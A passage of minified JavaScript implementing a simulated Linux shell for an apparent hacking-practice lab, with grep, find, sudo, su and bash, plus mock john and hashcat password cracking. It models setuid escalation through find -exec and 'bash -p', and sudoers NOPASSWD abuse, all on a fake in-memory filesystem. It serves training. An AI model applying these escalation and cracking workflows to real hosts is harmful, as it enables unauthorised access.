    if (f2.r || f2.R) files = (_.length ? _ : ["."]).flatMap((d) => x.fs.walk(x.path(d)).filter((p) => x.fs.get(p).type === "f" && x.fs.can(x.u, p, "r")));
    let hit = 0;
    const multi = (files.length > 1 || f2.r) && !f2.h;
    const go = (name, text) => {
      const L2 = lines(text);
      let n = 0, until = -1;
      L2.forEach((l2, i) => {
        re.lastIndex = 0;
        const ok2 = re.test(l2) !== !!f2.v;
        if (ok2) {
          n++;
          hit++;
          until = i + +(f2.A || 0);
        }
        if (f2.c || f2.l || f2.q || !ok2 && i > until) return;
        const pre = (multi ? c.magenta(name) + ":" : "") + (f2.n ? c.green(i + 1) + ":" : "");
        if (f2.o && !f2.v) {
          re.lastIndex = 0;
          for (const m2 of l2.matchAll(re)) x.out(pre + m2[0] + "\n");
        } else x.out(pre + (f2.v || !x.tty ? l2 : l2.replace(re, (m2) => m2 && c.red(m2))) + "\n");
      });
      if (f2.c) x.out((multi ? name + ":" : "") + n + "\n");
      if (f2.l && n) x.out(name + "\n");
    };
    if (!files.length) go("(stdin)", x.stdin ?? "");
    for (const p of files) {
      try {
        go(p, x.read(p));
      } catch (e) {
        x.err(e.message + "\n");
      }
    }
    return hit ? 0 : 1;
  });
  def("find", async (x) => {
    const a = [...x.args], roots = [];
    while (a.length && a[0][0] !== "-") roots.push(a.shift());
    const T = [];
    let exec = null, del = false;
    while (a.length) {
      const k = a.shift();
      if (k === "-name" || k === "-iname") {
        const re = new RegExp("^" + a.shift().replace(/[.+^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*").replace(/\?/g, ".") + "$", k === "-iname" ? "i" : "");
        T.push((p) => re.test(basename(p)));
      } else if (k === "-type") {
        const t2 = a.shift();
        T.push((p, n) => n.type === t2);
      } else if (k === "-user") {
        const t2 = a.shift();
        T.push((p, n) => n.owner === t2);
      } else if (k === "-perm") {
        const t2 = a.shift(), all = /^[-/]/.test(t2), s2 = t2.replace(/^[-/]/, "");
        const m2 = /^[0-7]+$/.test(s2) ? parseInt(s2, 8) : /u[=+]s/.test(s2) ? 2048 : /o[=+]w/.test(s2) ? 2 : 0;
        T.push((p, n) => all ? (n.mode & m2) === m2 : n.mode === m2);
      } else if (k === "-writable") T.push((p) => x.fs.can(x.u, p, "w"));
      else if (k === "-readable") T.push((p) => x.fs.can(x.u, p, "r"));
      else if (k === "-mmin") {
        const t2 = +a.shift().replace("-", "");
        T.push((p, n) => Date.now() - n.mtime < t2 * 6e4);
      } else if (k === "-mtime") {
        const t2 = +a.shift().replace("-", "");
        T.push((p, n) => Date.now() - n.mtime < t2 * 864e5);
      } else if (k === "-delete") del = true;
      else if (k === "-exec") {
        exec = [];
        while (a.length && a[0] !== ";" && a[0] !== "+") exec.push(a.shift());
        a.shift();
      } else if (k === "-quit" || k === "-print" || k === "-ls") continue;
      else if (k === "-maxdepth") a.shift();
      else throw E(`find: unknown predicate \`${k}'`);
    }
    let rc = 0;
    for (const r of roots.length ? roots : ["."]) {
      const base = x.path(r);
      if (!x.fs.get(base)) {
        x.err(`find: '${r}': No such file or directory
`);
        rc = 1;
        continue;
      }
      const blocked = [];
      for (const p of x.fs.walk(base)) {
        if (blocked.some((b) => p.startsWith(b + "/"))) continue;
        const n = x.fs.get(p);
        if (!n) continue;
        const show2 = r + p.slice(base.length) || r;
        if (n.type === "d" && !(x.fs.can(x.u, p, "r") && x.fs.can(x.u, p, "x"))) {
          blocked.push(p);
          x.err(`find: '${show2.replace("//", "/")}': Permission denied
`);
        }
        if (!T.every((t2) => t2(p, n))) continue;
        if (exec) {
          const d = x.sh.frames.length;
          await x.call(exec.map((e) => e.replace("{}", p)), x.u.suid && exec.includes("-p") ? x.u.suid : x.u);
          if (x.sh.frames.length > d) return 0;
        } else if (del) x.fs.rm(p);
        else x.out(show2.replace("//", "/") + "\n");
      }
    }
    return rc;
  });
  def("wc", (x) => {
    const { f: f2, _ } = opt(x.args), s2 = x.input(_), a = [];
    const all = !(f2.l || f2.w || f2.c);
    if (f2.l || all) a.push(lines(s2).length);
    if (f2.w || all) a.push(s2.split(/\s+/).filter(Boolean).length);
    if (f2.c || all) a.push(s2.length);
    x.out(a.join(" ") + (_[0] ? " " + _[0] : "") + "\n");
  });
  def("sort", (x) => {
    const { f: f2, _ } = opt(x.args, "k t");
    let L2 = lines(x.input(_));
    const k = f2.k ? parseInt(f2.k) - 1 : null, g = (l2) => k == null ? l2.trim() : l2.trim().split(f2.t || /\s+/)[k] || "";
    L2.sort((a, b) => f2.n || f2.h ? (parseFloat(g(a)) || 0) - (parseFloat(g(b)) || 0) : g(a) < g(b) ? -1 : g(a) > g(b) ? 1 : 0);
    if (f2.r) L2.reverse();
    if (f2.u) L2 = [...new Set(L2)];
    if (L2.length) x.out(L2.join("\n") + "\n");
  });
  def("uniq", (x) => {
    const { f: f2, _ } = opt(x.args), R = [];
    for (const l2 of lines(x.input(_))) {
      const z = R[R.length - 1];
      if (z && z[0] === l2) z[1]++;
      else R.push([l2, 1]);
    }
    const K2 = f2.d ? R.filter((r) => r[1] > 1) : R;
    if (K2.length) x.out(K2.map((r) => f2.c ? `${lpad(r[1], 7)} ${r[0]}` : r[0]).join("\n") + "\n");
  });
  def("cut", (x) => {
    const { f: f2, _ } = opt(x.args, "d f c");
    const sel = (n) => (f2.f || f2.c || "1").split(",").some((r) => {
      const [a, b] = r.split("-");
      return r.includes("-") ? n >= (+a || 1) && n <= (+b || 1e9) : n === +a;
    });
    x.out(lines(x.input(_)).map((l2) => f2.c ? [...l2].filter((_2, i) => sel(i + 1)).join("") : l2.split(f2.d || "	").filter((_2, i) => sel(i + 1)).join(f2.d || "	")).join("\n") + "\n");
  });
  def("tr", (x) => {
    const { f: f2, _ } = opt(x.args);
    const ex = (s2) => s2.replace(/\\n/g, "\n").replace(/(.)-(.)/g, (m2, a2, b2) => {
      let o = "";
      for (let i = a2.charCodeAt(0); i <= b2.charCodeAt(0); i++) o += String.fromCharCode(i);
      return o;
    });
    const a = ex(_[0] || ""), b = ex(_[1] || "");
    x.out([...x.stdin ?? ""].map((ch) => {
      const i = a.indexOf(ch);
      return i < 0 ? ch : f2.d ? "" : b[Math.min(i, b.length - 1)] ?? ch;
    }).join(""));
  });
  def("awk", (x) => {
    const { f: f2, _ } = opt(x.args, "F");
    const prog = _.shift();
    if (!prog) throw E("usage: awk [-F sep] 'pattern {action}' [file]", 2);
    const m2 = prog.trim().match(/^(.*?)\s*(?:\{([\s\S]*)\})?$/s), cond = m2[1].trim(), act = (m2[2] ?? "print").trim();
    const val = (e, F, l2) => {
      e = e.trim();
      if (/^".*"$/.test(e)) return e.slice(1, -1).replace(/\\t/g, "	");
      if (e === "$0") return l2;
      if (e === "$NF") return F[F.length - 1] ?? "";
      let k;
      if (k = e.match(/^\$\(NF-(\d+)\)$/)) return F[F.length - 1 - k[1]] ?? "";
      if (k = e.match(/^\$(\d+)$/)) return F[k[1] - 1] ?? "";
      if (e === "NF") return F.length;
      if (/^\d+$/.test(e)) return +e;
      throw E(`awk: unsupported expression: ${e}`);
    };
    for (const l2 of lines(x.input(_))) {
      const F = f2.F ? l2.split(f2.F) : l2.trim().split(/\s+/);
      let ok2 = true, k;
      if (cond) {
        if (k = cond.match(/^(?:(\$\w+)\s*~\s*)?\/(.*)\/$/)) ok2 = rx(k[2]).test(k[1] ? val(k[1], F, l2) : l2);
        else if (k = cond.match(/^(\S+)\s*(==|!=|>=|<=|>|<)\s*(.+)$/)) {
          const a = val(k[1], F, l2), b = val(k[3], F, l2);
          ok2 = { "==": a == b, "!=": a != b, ">": +a > +b, "<": +a < +b, ">=": +a >= +b, "<=": +a <= +b }[k[2]];
        } else throw E(`awk: unsupported pattern: ${cond}`);
      }
      if (!ok2) continue;
      const p = act.match(/^print\s*(.*?);?$/);
      if (!p) throw E("awk: only the print action is available here");
      if (!p[1]) x.out(l2 + "\n");
      else x.out(p[1].split(/,(?=(?:[^"]*"[^"]*")*[^"]*$)/).map((g) => g.trim().split(/\s+(?=(?:[^"]*"[^"]*")*[^"]*$)/).map((e) => val(e, F, l2)).join("")).join(" ") + "\n");
    }
  });
  def("sed", (x) => {
    const { f: f2, _ } = opt(x.args, "e");
    const prog = f2.e ?? _.shift();
    if (!prog) throw E("usage: sed [-i] SCRIPT [FILE]...");
    const ere = f2.E || f2.r;
    const S = [];
    for (const part of prog.split(/;(?![^/]*\/[gip]*$)/)) {
      const t2 = part.trim();
      let k;
      if (k = t2.match(/^(?:\/(.+?)\/)?s(.)((?:\\.|(?!\2).)*)\2((?:\\.|(?!\2).)*)\2([gip]*)$/)) {
        const re = rx(ere ? k[3] : bre(k[3]), (k[5].includes("g") ? "g" : "") + (k[5].includes("i") ? "i" : "")), to = k[4].replace(/\$/g, "$$$$").replace(/\\(\d)/g, "$$$1").replace(/&/g, "$$&").replace(/\\(.)/g, "$1"), g = k[1] && rx(k[1]);
        S.push((l2) => !g || g.test(l2) ? l2.replace(re, to) : l2);
      } else if (k = t2.match(/^\/(.+)\/d$/)) {
        const re = rx(ere ? k[1] : bre(k[1]));
        S.push((l2) => re.test(l2) ? null : l2);
      } else if (k = t2.match(/^(\d+)(?:,(\d+))?d$/)) S.push((l2, i) => i >= +k[1] && i <= +(k[2] || k[1]) ? null : l2);
      else if ((k = t2.match(/^(\d+)(?:,(\d+))?p$/)) && f2.n) S.push((l2, i) => i >= +k[1] && i <= +(k[2] || k[1]) ? l2 : null);
      else throw E(`sed: unsupported expression: ${t2}`);
    }
    const go = (s2) => lines(s2).map((l2, i) => S.reduce((a, g) => a === null ? null : g(a, i + 1), l2)).filter((l2) => l2 !== null).join("\n") + "\n";
    if (f2.i) for (const p of _) x.write(p, go(x.read(p)));
    else x.out(go(x.input(_)));
  });
  def("tee", (x) => {
    const { f: f2, _ } = opt(x.args);
    for (const p of _) x.write(p, (f2.a && x.fs.get(x.path(p)) ? x.read(p) : "") + (x.stdin ?? ""));
    x.out(x.stdin ?? "");
  });
  def("mkdir", (x) => {
    const { _ } = opt(x.args);
    for (const a of _) {
      const p = x.path(a);
      if (x.fs.get(p)) throw E(`mkdir: cannot create directory '${a}': File exists`);
      if (!x.fs.canCreate(x.u, p) && !x.args.includes("-p")) throw E(`mkdir: cannot create directory '${a}': Permission denied`);
      x.fs.mkdirp(p, { owner: x.u.name, group: x.u.name, mtime: Date.now() });
    }
  });
  def("touch", (x) => {
    for (const a of x.args) x.write(a, x.fs.read(x.path(a)));
  });
  def("rm rmdir", (x) => {
    const { f: f2, _ } = opt(x.args);
    for (const a of _) {
      const p = x.path(a), n = x.fs.get(p);
      if (!n) {
        if (f2.f) continue;
        throw E(`rm: cannot remove '${a}': No such file or directory`);
      }
      if (n.type === "d" && !f2.r && !f2.R && x.name === "rm") throw E(`rm: cannot remove '${a}': Is a directory`);
      if (!x.fs.can(x.u, dirname(p), "w")) throw E(`rm: cannot remove '${a}': Permission denied`);
      if (["/", "/usr", "/bin", "/etc", "/usr/bin"].includes(p)) throw E("rm: refusing to remove a system directory");
      x.fs.rm(p);
      x.w.emit("fs", { host: x.h.name, path: p, rm: true });
    }
  });
  var copy = (x, move) => {
    const { _ } = opt(x.args);
    if (_.length < 2) throw E(`${x.name}: missing file operand`);
    const dst = _.pop(), D = x.path(dst);
    for (const a of _) {
      const s2 = x.path(a), n = x.fs.get(s2);
      if (!n) throw E(`${x.name}: cannot stat '${a}': No such file or directory`);
      const to = x.fs.get(D)?.type === "d" ? (D === "/" ? "" : D) + "/" + basename(s2) : D;
      if (!x.fs.can(x.u, s2, "r")) throw E(`${x.name}: cannot open '${a}' for reading: Permission denied`);
      if (n.type === "d" && !move && !/r|R|a/.test(x.args.join("").match(/-\w+/)?.[0] || "")) throw E(`cp: -r not specified; omitting directory '${a}'`);
      if (!x.fs.canCreate(x.u, to)) throw E(`${x.name}: cannot create regular file '${to}': Permission denied`);
      for (const p of x.fs.walk(s2)) {
        const m2 = x.fs.get(p), t2 = to + p.slice(s2.length);
        if (m2.type === "d") x.fs.mkdirp(t2, { owner: x.u.name });
        else x.fs.put(t2, m2.content, move ? { ...m2, mtime: m2.mtime } : { mode: m2.mode & 511, owner: x.u.name, group: x.u.name });
      }
      if (move) x.fs.rm(s2);
      x.w.emit("fs", { host: x.h.name, path: to });
    }
  };
  def("cp", (x) => copy(x, false));
  def("mv", (x) => copy(x, true));
  def("chmod", (x) => {
    const { _ } = { _: x.args.filter((a) => a !== "-R") };
    const [m2, ...F] = _;
    if (!F.length) throw E("chmod: missing operand");
    for (const a of F) {
      const p = x.path(a), n = x.fs.get(p);
      if (!n) throw E(`chmod: cannot access '${a}': No such file or directory`);
      if (x.u.uid !== 0 && n.owner !== x.u.name) throw E(`chmod: changing permissions of '${a}': Operation not permitted`);
      for (const q of x.args.includes("-R") ? x.fs.walk(p) : [p]) {
        const g = x.fs.get(q);
        if (/^[0-7]{3,4}$/.test(m2)) g.mode = parseInt(m2, 8);
        else for (const part of m2.split(",")) {
          const k = part.match(/^([ugoa]*)([+\-=])([rwxst]*)$/);
          if (!k) throw E(`chmod: invalid mode: '${m2}'`);
          const who = k[1] && !k[1].includes("a") ? k[1] : "ugo";
          let b = 0;
          for (const w of who) {
            const s2 = { u: 6, g: 3, o: 0 }[w];
            for (const r of k[3]) {
              if (r === "s") b |= w === "u" ? 2048 : w === "g" ? 1024 : 0;
              else if (r === "t") b |= 512;
              else b |= { r: 4, w: 2, x: 1 }[r] << s2;
            }
          }
          if (k[2] === "+") g.mode |= b;
          else if (k[2] === "-") g.mode &= ~b;
          else {
            for (const w of who) g.mode &= ~(7 << { u: 6, g: 3, o: 0 }[w]);
            g.mode |= b;
          }
        }
      }
      x.w.emit("fs", { host: x.h.name, path: p });
    }
  });
  def("chown", (x) => {
    x.root();
    const [o, ...F] = x.args.filter((a) => a !== "-R");
    const [u, g] = o.split(":");
    for (const a of F) for (const q of x.fs.walk(x.path(a))) {
      const n = x.fs.get(q);
      if (u) n.owner = u;
      if (g) n.group = g;
      x.w.emit("fs", { host: x.h.name, path: q });
    }
  });
  def("stat", (x) => {
    for (const a of x.args) {
      const p = x.path(a), n = x.fs.get(p);
      if (!n) throw E(`stat: cannot statx '${a}': No such file or directory`);
      x.out(`  File: ${a}
  Size: ${(n.content || "").length}
Access: (${n.mode.toString(8).padStart(4, "0")}/${modeStr(n)})  Uid: (${n.owner})  Gid: (${n.group})
Modify: ${new Date(n.mtime).toISOString()}
`);
    }
  });
  def("file", (x) => {
    for (const a of x.args) {
      const n = x.fs.get(x.path(a));
      if (!n) {
        x.out(`${a}: cannot open (No such file or directory)
`);
        continue;
      }
      const s2 = n.content || "";
      x.out(`${a}: ${n.type === "d" ? "directory" : s2.startsWith("\x7FELF") ? "ELF 64-bit LSB pie executable, x86-64, dynamically linked, stripped" : s2.startsWith("MZ") ? "PE32+ executable (GUI) x86-64, for MS Windows" : s2.startsWith("#!") ? `${s2.split("\n")[0].slice(2).trim()} script, ASCII text executable` : /PRIVATE KEY/.test(s2) ? "OpenSSH private key" : s2.startsWith("PK") ? "Zip archive data" : s2 ? "ASCII text" : "empty"}
`);
    }
  });
  def("strings", (x) => {
    const s2 = x.input(opt(x.args, "n")._);
    x.out((s2.match(/[\x20-\x7e]{4,}/g) || []).join("\n") + "\n");
  });
  def("xxd hexdump", (x) => {
    const { f: f2, _ } = opt(x.args, "l");
    if (f2.r) return x.out((x.input(_).replace(/\s/g, "").match(/../g) || []).map((h2) => String.fromCharCode(parseInt(h2, 16))).join(""));
    const s2 = x.input(_).slice(0, +(f2.l || 512));
    if (f2.p) return x.out([...s2].map((ch) => ch.charCodeAt(0).toString(16).padStart(2, "0")).join("") + "\n");
    for (let i = 0; i < s2.length; i += 16) {
      const k = s2.slice(i, i + 16);
      x.out(`${i.toString(16).padStart(8, "0")}: ${pad([...k].map((ch) => (ch.charCodeAt(0) & 255).toString(16).padStart(2, "0")).join("").replace(/(.{4})/g, "$1 "), 40)} ${k.replace(/[^\x20-\x7e]/g, ".")}
`);
    }
  });
  def("diff", (x) => {
    const [a, b] = x.args.filter((q) => q[0] !== "-").map((p) => lines(x.read(p)));
    const A = new Set(a), B = new Set(b);
    let d = 0;
    a.forEach((l2, i) => {
      if (!B.has(l2)) {
        d = 1;
        x.out(c.red(`${i + 1}< ${l2}
`));
      }
    });
    b.forEach((l2, i) => {
      if (!A.has(l2)) {
        d = 1;
        x.out(c.green(`${i + 1}> ${l2}
`));
      }
    });
    return d;
  });
  def("nano vim vi edit", async (x) => {
    const a = x.args.find((q) => q[0] !== "-");
    if (!a) throw E(`${x.name}: give a file name, for example: ${x.name} notes.txt`);
    const p = x.path(a), n = x.fs.get(p);
    if (n?.type === "d") throw E(`${a} is a directory`);
    if (n && !x.fs.can(x.u, p, "r")) throw E(`${x.name}: ${a}: Permission denied`);
    if (!x.io.edit) throw E(`${x.name}: needs an interactive terminal`);
    x.io.edit({ host: x.h, path: p, user: x.u, fs: x.fs });
    x.out(c.dim(`Opened ${p} in the editor window.${x.fs.canCreate(x.u, p) ? "" : " Read-only for you: use sudo to change it."}
`));
  });
  def("base64", (x) => {
    const { f: f2, _ } = opt(x.args, "w");
    const s2 = x.input(_);
    try {
      x.out(f2.d || f2.decode ? b64d(s2) : b64e(s2) + "\n");
    } catch {
      throw E("base64: invalid input");
    }
  });
  var HF = { md5sum: md52, sha1sum: sha12, sha256sum: sha2562, sha512sum: sha5122 };
  for (const k in HF) def(k, (x) => {
    const { f: f2, _ } = opt(x.args);
    if (f2.c) {
      let bad = 0;
      for (const l2 of lines(x.input(_))) {
        const [h2, p] = l2.split(/\s+\*?/);
        let ok2 = false;
        try {
          ok2 = HF[k](x.read(p)) === h2;
        } catch {
        }
        if (!ok2) bad++;
        x.out(`${p}: ${ok2 ? c.green("OK") : c.red("FAILED")}
`);
      }
      if (bad) x.err(`${k}: WARNING: ${bad} computed checksum(s) did NOT match
`);
      return bad ? 1 : 0;
    }
    if (!_.length) return x.out(`${HF[k](x.stdin ?? "")}  -
`);
    for (const p of _) x.out(`${HF[k](x.read(p))}  ${p}
`);
  });
  def("hashid", (x) => {
    const h2 = (x.args[0] || x.stdin || "").trim();
    const t2 = h2.startsWith("$sim$") ? ["Lab shadow hash (salted SHA-256, john format: simshadow)"] : /^\$2[aby]\$/.test(h2) ? ["bcrypt"] : /^[a-f0-9]{32}$/i.test(h2) ? ["MD5", "NTLM", "MD4"] : /^[a-f0-9]{40}$/i.test(h2) ? ["SHA-1"] : /^[a-f0-9]{64}$/i.test(h2) ? ["SHA-256"] : /^[a-f0-9]{128}$/i.test(h2) ? ["SHA-512"] : null;
    x.out(t2 ? `Analyzing '${h2}'
${t2.map((q) => `[+] ${q}`).join("\n")}
` : "Unknown hash format\n");
  });
  def("openssl", async (x) => {
    const [sub, ...r] = x.args;
    const V = "in out pass iter";
    const f2 = {};
    const _ = [];
    for (let i = 0; i < r.length; i++) {
      const k = r[i].replace(/^-/, "");
      if (r[i][0] === "-" && V.split(" ").includes(k)) f2[k] = r[++i];
      else if (r[i][0] === "-") f2[k] = true;
      else _.push(r[i]);
    }
    if (sub === "rand") {
      const b = crypto.getRandomValues(new Uint8Array(+_[0] || 16));
      return x.out((f2.base64 ? btoa(String.fromCharCode(...b)) : [...b].map((q) => q.toString(16).padStart(2, "0")).join("")) + "\n");
    }
    if (sub === "dgst") return x.out(`SHA2-256(${_[0] || "stdin"})= ${sha2562(x.input(_))}
`);
    if (sub === "enc") {
      if (!f2["aes-256-cbc"]) throw E("openssl: this lab supports the -aes-256-cbc cipher");
      const pw = String(f2.pass || "").replace(/^pass:/, "") || await x.prompt("enter AES-256-CBC password:", true);
      if (!pw) throw E("openssl: no password given");
      const src = f2.in ? x.read(f2.in) : x.stdin ?? "", iter = +(f2.iter || 1e4);
      const kd = async (salt) => {
        const k = await crypto.subtle.importKey("raw", enc(pw), "PBKDF2", false, ["deriveBits"]);
        const b = new Uint8Array(await crypto.subtle.deriveBits({ name: "PBKDF2", salt, iterations: iter, hash: "SHA-256" }, k, 384));
        return [await crypto.subtle.importKey("raw", b.slice(0, 32), "AES-CBC", false, ["encrypt", "decrypt"]), b.slice(32)];
      };
      let o;
      if (f2.d) {
        try {
          const raw = Uint8Array.from(atob(src.replace(/\s/g, "")), (q) => q.charCodeAt(0));
          const [k, iv] = await kd(raw.slice(8, 16));
          o = new TextDecoder().decode(await crypto.subtle.decrypt({ name: "AES-CBC", iv }, k, raw.slice(16)));
        } catch {
          throw E("bad decrypt (wrong password, or the file is not base64: add -a)");
        }
      } else {
        const salt = crypto.getRandomValues(new Uint8Array(8)), [k, iv] = await kd(salt), ct = new Uint8Array(await crypto.subtle.encrypt({ name: "AES-CBC", iv }, k, enc(src)));
        o = btoa(String.fromCharCode(...enc("Salted__"), ...salt, ...ct)).replace(/(.{64})/g, "$1\n").trim() + "\n";
        if (!f2.a) x.err(c.dim("note: output is base64 (-a) in this lab\n"));
      }
      if (f2.out) x.write(f2.out, o);
      else x.out(o);
      return 0;
    }
    throw E("usage: openssl enc|dgst|rand ...");
  });
  var wl = (x, p) => lines(x.read(p)).filter(Boolean);
  async function crack(x, hashes, words2, fn) {
    const found = [];
    let n = 0;
    for (const w of words2) {
      if (++n % 200 === 0) await x.sleep(120);
      for (const h2 of hashes) if (!h2.pw && fn(w, h2)) {
        h2.pw = w;
        found.push(h2);
        x.out(`${c.yellow(pad(w, 20))} (${h2.user || "?"})
`);
      }
      if (hashes.every((h2) => h2.pw)) break;
    }
    return { found, n };
  }
  def("john", async (x) => {
    const { f: f2, _ } = opt(x.args);
    if (!_.length) throw E("usage: john --wordlist=FILE [--format=raw-md5|raw-sha256|simshadow] HASHFILE");
    const pot = x.h.pot ??= {};
    const H2 = lines(x.read(_[0])).filter(Boolean).map((l2) => {
      const p = l2.split(":");
      const h2 = p.length > 1 ? p[1].replace(/^!/, "") : p[0];
      return { user: p.length > 1 ? p[0] : "", h: h2.trim() };
    }).filter((h2) => h2.h && h2.h !== "*" && h2.h.length > 20);
    if (f2.show) {
      const K2 = H2.filter((h2) => pot[h2.h]);
      K2.forEach((h2) => x.out(`${h2.user || "?"}:${pot[h2.h]}
`));
      return x.out(`
${K2.length} password hash${K2.length === 1 ? "" : "es"} cracked, ${H2.length - K2.length} left
`);
    }
    if (!H2.length) throw E("No password hashes loaded (see FAQ)");
    const h0 = H2[0].h, kind = f2.format || (h0.startsWith("$sim$") ? "simshadow" : { 32: "raw-md5", 40: "raw-sha1", 64: "raw-sha256" }[h0.length]);
    const fn = { "raw-md5": (w, h2) => md52(w) === h2.h, "raw-sha1": (w, h2) => sha12(w) === h2.h, "raw-sha256": (w, h2) => sha2562(w) === h2.h, simshadow: (w, h2) => {
      const [, , s2, d] = h2.h.split("$");
      return sha2562(s2 + w) === d;
    } }[kind.toLowerCase()];
    if (!fn) throw E(`Unknown ciphertext format name requested: ${kind}`);
    x.out(`Loaded ${H2.length} password hash${H2.length > 1 ? "es" : ""} (${kind})
`);
    await x.sleep(500);
    const t2 = f2.wordlist;
    if (!t2 || t2 === true) x.out(c.dim("No --wordlist given, using /usr/share/wordlists/common.txt\n"));
    const { found, n } = await crack(x, H2, wl(x, t2 && t2 !== true ? t2 : "/usr/share/wordlists/common.txt"), fn);
    found.forEach((h2) => pot[h2.h] = h2.pw);
    x.out(`${found.length}g ${n} words tried. Session completed.
`);
    x.w.emit("cracked", { users: found.map((h2) => h2.user), pws: found.map((h2) => h2.pw) });
  });
  def("hashcat", async (x) => {
    const { f: f2, _ } = opt(x.args, "m a o");
    const fn = { 0: md52, 100: sha12, 1400: sha2562 }[f2.m ?? 0];
    if (!fn) throw E("hashcat: this lab supports -m 0 (MD5), 100 (SHA1) and 1400 (SHA2-256)");
    if (_.length < 2) throw E("usage: hashcat -m MODE -a 0 HASHFILE WORDLIST");
    const H2 = lines(x.read(_[0])).filter(Boolean).map((l2) => {
      const p = l2.split(":");
      return { user: p[1] ? p[0] : "", h: p[1] || p[0] };
    });
    x.out("hashcat (v6.2.6) starting\n");
    const { found, n } = await crack(x, H2, wl(x, _[1]), (w, h2) => fn(w) === h2.h);
    x.out(`
Status...........: ${found.length === H2.length ? "Cracked" : "Exhausted"}
Recovered........: ${found.length}/${H2.length}
Progress.........: ${n}
`);
    x.w.emit("cracked", { users: found.map((h2) => h2.user), pws: found.map((h2) => h2.pw) });
  });
  def("whoami", (x) => x.out(x.u.name + "\n"));
  def("id", (x) => {
    const u = x.args[0] ? x.h.users[x.args[0]] : x.u;
    if (!u) throw E(`id: '${x.args[0]}': no such user`);
    x.out(`uid=${u.uid}(${u.name}) gid=${u.uid}(${u.name}) groups=${u.groups.map((g) => `${g === u.name ? u.uid : g === "sudo" ? 27 : g === "adm" ? 4 : 990}(${g})`).join(",")}
`);
  });
  def("groups", (x) => x.out(x.u.groups.join(" ") + "\n"));
  def("hostname", (x) => x.out(x.args.includes("-I") ? x.h.ips.join(" ") + "\n" : x.h.name + "\n"));
  def("uname", (x) => x.out(x.args[0] === "-a" ? `Linux ${x.h.name} 6.1.0-28-amd64 #1 SMP x86_64 GNU/Linux
` : "Linux\n"));
  def("date", (x) => x.out((/* @__PURE__ */ new Date()).toString() + "\n"));
  def("uptime", (x) => x.out(` ${hms(Date.now())} up 9 days,  2:14,  ${x.h.sessions.length + 1} users,  load average: ${(x.h.procs.reduce((a, p) => a + p.cpu, 0) / 100 + 0.08).toFixed(2)}, 0.10, 0.09
`));
  def("w who", (x) => {
    x.out("USER     TTY      FROM             LOGIN@\n");
    x.h.sessions.filter((s2) => x.h.procs.some((p) => p.pid === s2.pid)).forEach((s2, i) => x.out(`${pad(s2.user, 8)} pts/${i}    ${pad(s2.src, 16)} ${hms(s2.t).slice(0, 5)}
`));
  });
  def("last", (x) => {
    [...x.h.sessions].reverse().forEach((s2, i) => x.out(`${pad(s2.user, 8)} pts/${i}    ${pad(s2.src, 16)} ${lsDate(s2.t)}${x.h.procs.some((p) => p.pid === s2.pid) ? "   still logged in" : ""}
`));
  });
  function sudoRules(h2, u) {
    const R = [];
    for (const l2 of lines(h2.fs.read("/etc/sudoers"))) {
      const m2 = l2.match(/^(%?[\w-]+)\s+ALL=\(([^)]+)\)\s*(NOPASSWD:)?\s*(.+)$/);
      if (m2 && (m2[1] === u.name || m2[1][0] === "%" && u.groups.includes(m2[1].slice(1)))) R.push({ as: m2[2], np: !!m2[3], cmds: m2[4].split(",").map((s2) => s2.trim()) });
    }
    return R;
  }
  async function askPw(x, u, t2) {
    for (let i = 0; i < 3; i++) {
      const p = await x.prompt(t2, true);
      if (p == null) return false;
      if (u.pass && p === u.pass) return true;
      await x.sleep(400);
      x.err("Sorry, try again.\n");
    }
    return false;
  }
  def("sudo", async (x) => {
    let a = [...x.args], as = "root";
    const R = sudoRules(x.h, x.u);
    const list2 = a[0] === "-l";
    while (a[0]?.[0] === "-" && !list2) {
      const k = a.shift();
      if (k === "-u") as = a.shift();
      else if (k === "-i" || k === "-s") a = ["bash"];
    }
    if (!list2 && !a.length) throw E("usage: sudo command");
    const root = x.u.uid === 0;
    const tgt = x.h.users[as];
    if (!tgt) throw E(`sudo: unknown user ${as}`);
    const full = (n) => n.includes("/") ? x.path(n) : n === "bash" || n === "sh" ? "/bin/" + n : "/usr/bin/" + n;
    let ok2 = root ? { np: true } : null;
    if (list2) {
      if (!R.length) throw E(`Sorry, user ${x.u.name} may not run sudo on ${x.h.name}.`);
      if (!root && !R.some((r) => r.np) && !await askPw(x, x.u, `[sudo] password for ${x.u.name}: `)) return 1;
      x.out(`User ${x.u.name} may run the following commands on ${x.h.name}:
`);
      R.forEach((r) => x.out(`    (${r.as}) ${r.np ? "NOPASSWD: " : ""}${r.cmds.join(", ")}
`));
      return 0;
    }
    const want = full(a[0]);
    if (!ok2) {
      for (const r of R) if (r.cmds.some((q) => q === "ALL" || q.split(" ")[0] === want && (!q.includes(" ") || q === [want, ...a.slice(1)].join(" ")))) {
        if (!ok2 || r.np) ok2 = r;
      }
    }
    if (!ok2) {
      x.w.log(x.h, "auth", `sudo: ${x.u.name} : command not allowed ; USER=root ; COMMAND=${want}`, { user: x.u.name, type: "sudo_fail", sev: "med" });
      throw E(R.length ? `Sorry, user ${x.u.name} is not allowed to execute '${want} ${a.slice(1).join(" ")}' as root on ${x.h.name}.` : `${x.u.name} is not in the sudoers file.`);
    }
    if (!ok2.np && !x.sh.f.sudoOk) {
      if (!await askPw(x, x.u, `[sudo] password for ${x.u.name}: `)) return 1;
      x.sh.f.sudoOk = true;
    }
    if (x.h.name !== "tayri") x.w.log(x.h, "auth", `sudo: ${x.u.name} : TTY=pts/0 ; PWD=${x.sh.f.cwd} ; USER=${as} ; COMMAND=${want} ${a.slice(1).join(" ")}`.trim(), { user: x.u.name, type: "sudo", sev: "info" });
    return x.call(a, tgt);
  });
  def("su", async (x) => {
    const n = x.args.filter((a) => a !== "-")[0] || "root", u = x.h.users[n];
    if (!u) throw E(`su: user ${n} does not exist`);
    if (x.u.uid !== 0 && !await (async () => {
      const p = await x.prompt("Password: ", true);
      return p != null && u.pass === p && !u.locked;
    })()) {
      x.w.log(x.h, "auth", `su: FAILED SU (to ${n}) ${x.u.name} on pts/0`, { user: x.u.name, type: "su_fail", sev: "med" });
      throw E("su: Authentication failure");
    }
    x.w.log(x.h, "auth", `su: (to ${n}) ${x.u.name} on pts/0`, { user: x.u.name, type: "su" });
    x.sh.push(x.h, n, { pid: x.sh.f.pid });
    x.w.emit("priv", { host: x.h.name, user: n });
  });
  def("bash sh dash", async (x) => {
    const p = x.args.includes("-p"), a = x.args.filter((q) => q !== "-p" && q !== "-i");
    let u = x.u;
    if (x.u.suid) u = p ? x.u.suid : x.h.users[x.u.name];
    if (a[0] === "-c") {
